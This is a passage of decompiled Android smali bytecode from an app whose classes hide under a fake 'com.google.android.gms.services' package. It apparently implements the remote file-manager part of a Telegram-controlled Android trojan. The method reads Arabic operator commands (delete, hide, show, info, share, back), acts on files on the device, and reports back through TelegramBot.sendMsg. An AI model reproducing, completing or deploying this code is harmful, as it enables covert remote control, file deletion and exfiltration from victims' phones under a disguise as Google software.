    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 656
    :cond_21
    const-string v6, "\ud83d\uddd1\ufe0f \u062d\u0630\u0641"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_23

    .line 657
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v6}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_22

    .line 658
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v6}, Lcom/google/android/gms/services/Features;->deleteFileDirect(Ljava/lang/String;)V

    .line 659
    const-string v6, ""

    sput-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    goto/16 :goto_6

    .line 661
    :cond_22
    const-string v6, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f - \u064a\u0631\u062c\u0649 \u0627\u062e\u062a\u064a\u0627\u0631 \u0645\u0644\u0641 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 664
    :cond_23
    const-string v6, "\ud83d\udd12 \u0625\u062e\u0641\u0627\u0621"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_25

    .line 665
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v6}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_24

    .line 666
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v6}, Lcom/google/android/gms/services/Features;->toggleFileHidden(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 668
    :cond_24
    const-string v6, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f - \u064a\u0631\u062c\u0649 \u0627\u062e\u062a\u064a\u0627\u0631 \u0645\u0644\u0641 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 671
    :cond_25
    const-string v6, "\ud83d\udc41\ufe0f \u0625\u0638\u0647\u0627\u0631"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_27

    .line 672
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v6}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_26

    .line 673
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v6}, Lcom/google/android/gms/services/Features;->toggleFileHidden(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 675
    :cond_26
    const-string v6, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f - \u064a\u0631\u062c\u0649 \u0627\u062e\u062a\u064a\u0627\u0631 \u0645\u0644\u0641 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 678
    :cond_27
    const-string v6, "\u2139\ufe0f \u0645\u0639\u0644\u0648\u0645\u0627\u062a"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_29

    .line 679
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v6}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_28

    .line 680
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v6}, Lcom/google/android/gms/services/Features;->showFileInfoAdvanced(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 682
    :cond_28
    const-string v6, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f - \u064a\u0631\u062c\u0649 \u0627\u062e\u062a\u064a\u0627\u0631 \u0645\u0644\u0641 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 685
    :cond_29
    const-string v6, "\ud83d\udce4 \u0645\u0634\u0627\u0631\u0643\u0629"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_2b

    .line 686
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v6}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_2a

    .line 687
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v6}, Lcom/google/android/gms/services/Features;->shareFileDirect(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 689
    :cond_2a
    const-string v6, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f - \u064a\u0631\u062c\u0649 \u0627\u062e\u062a\u064a\u0627\u0631 \u0645\u0644\u0641 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 692
    :cond_2b
    const-string v6, "\ud83d\udd19 \u0631\u062c\u0648\u0639"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_2c

    .line 693
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshFileManager()V

    .line 694
    const-string v6, ""

    sput-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    .line 695
    const-string v6, "\ud83d\udd19 *\u062a\u0645 \u0627\u0644\u0631\u062c\u0648\u0639 \u0625\u0644\u0649 \u0642\u0627\u0626\u0645\u0629 \u0627\u0644\u0645\u0644\u0641\u0627\u062a*"

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 698
    :cond_2c
    invoke-static {v7}, Lcom/google/android/gms/services/TelegramBot;->access$4(Ljava/lang/String;)V
    :try_end_6
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_6} :catch_0
    .catchall {:try_start_6 .. :try_end_6} :catchall_0

    goto/16 :goto_6

    :catch_1
    move-exception v1

    goto/16 :goto_5

    .line 726
    :catchall_1
    move-exception v0

    move-object v1, v0

    goto/16 :goto_7

    .line 709
    :catch_2
    move-exception v0

    goto/16 :goto_3

    :cond_2d
    move v1, v0

    goto/16 :goto_0

    :cond_2e
    move v0, v1

    goto/16 :goto_4
.end method
